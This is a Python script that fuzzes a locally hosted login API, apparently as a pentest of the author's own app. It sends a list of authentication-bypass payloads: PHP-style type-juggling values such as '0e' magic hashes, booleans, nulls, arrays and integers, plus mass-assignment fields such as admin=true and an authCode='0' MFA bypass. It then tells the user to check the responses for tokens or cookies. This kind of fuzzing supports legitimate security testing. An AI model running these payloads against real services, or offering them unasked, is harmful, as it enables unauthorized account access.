import requests
import json
import sys

BASE_URL = "http://127.0.0.1:5000"
LOGIN_PATH = "/api/v2/auth/login/username"
USERNAME = "testuser"

class Colors:
    RED = '\033[91m'
    GREEN = '\033[92m'
    YELLOW = '\033[93m'
    CYAN = '\033[96m'
    BOLD = '\033[1m'
    GRAY = '\033[90m'
    RESET = '\033[0m'

def log(msg, color=""):
    print(f"{color}{msg}{Colors.RESET}")

PAYLOADS = [
    # --- PHP-style type juggling (if backend loosely compares password/hash) ---
    {"password": "type juggling", "label": "non-empty string (truthy bypass)"},
    {"password": "0", "label": "string '0' == false/null coercion"},
    {"password": "", "label": "empty string"},
    {"password": "0e12345", "label": "magic hash 0e... (MD5/SHA coercion)"},
    {"password": "0e123", "label": "0e-prefix numeric string"},

    # --- Array injection (forces loose comparison failures) ---
    {"password": ["a"], "label": "array value (breaks string comparison)"},
    {"password": [[]], "label": "nested array"},
    {"password": [{"x": True}], "label": "array of dicts"},

    # --- Boolean / null payloads ---
    {"password": True, "label": "JSON boolean true (truthy)"},
    {"password": False, "label": "JSON boolean false"},
    {"password": None, "label": "JSON null"},
    {"password": 1, "label": "JSON integer 1"},
    {"password": 0, "label": "JSON integer 0 (== false, == empty)"},
    {"password": -1, "label": "negative int"},

    # --- Whitespace / control character coercion ---
    {"password": " \t\r\n", "label": "whitespace-only string"},
    {"password": "true", "label": "string literal 'true'"},
    {"password": "false", "label": "string literal 'false'"},
    {"password": "null", "label": "string literal 'null'"},
    {"password": "undefined", "label": "string 'undefined'"},

    # --- Numeric-string edge cases ---
    {"password": "1", "label": "string '1'"},
    {"password": "0e", "label": "partial magic-hash prefix"},
    {"password": "1e1", "label": "scientific notation-ish"},

    # --- Extra keys (mass assignment / unexpected field handling) ---
    # These sent as separate payloads below; see EXTRA_KEY_TESTS
]

EXTRA_KEY_TESTS = [
    {"password": "x", "username": USERNAME, "admin": True, "label": "mass-assigned 'admin' key"},
    {"password": "x", "username": USERNAME, "authCode": "0", "label": "authCode='0' (bypass MFA?)"},
    {"password": "x", "username": USERNAME, "captchaToken": None, "label": "captchaToken null"},
    {"password": "x", "username": USERNAME, "trustDevice": True, "label": "trustDevice=true"},
]

def try_login(session, username, password_value, extra_label=""):
    """Send a login POST and report status/details."""
    payload = {
        "username": username,
        "password": password_value,
        "captchaToken": "ignore",
        "authCode": "",
        "trustDevice": False,
        "tz": "America/Chicago",
    }
    try:
        resp = session.post(f"{BASE_URL}{LOGIN_PATH}", json=payload, timeout=10)
        body = resp.text[:300]
    except Exception as e:
        body = f"<error: {e}>"
        resp = None
    status = "??? no-response"
    if resp is not None:
        status = f"HTTP {resp.status_code}"
    log(f"[{status}] {extra_label or repr(password_value)} -> {body}", Colors.GRAY)
    return resp

def main():
    username = sys.argv[1] if len(sys.argv) > 1 else USERNAME
    log(f"🎯 Local auth pentest -> {BASE_URL}{LOGIN_PATH}  (user: {username})", Colors.BOLD)

    session = requests.Session()
    session.headers.update({"User-Agent": "auth-fuzzer/1.0"})

    for p in PAYLOADS:
        try_login(session, username, p["password"], p["label"])

    for p in EXTRA_KEY_TESTS:
        try_login(session, username, p["password"], p["label"])

    log("\n✅ Done. Inspect responses for 'success', 'token', 'user', or auth cookies.", Colors.GREEN)

if __name__ == "__main__":
    main()
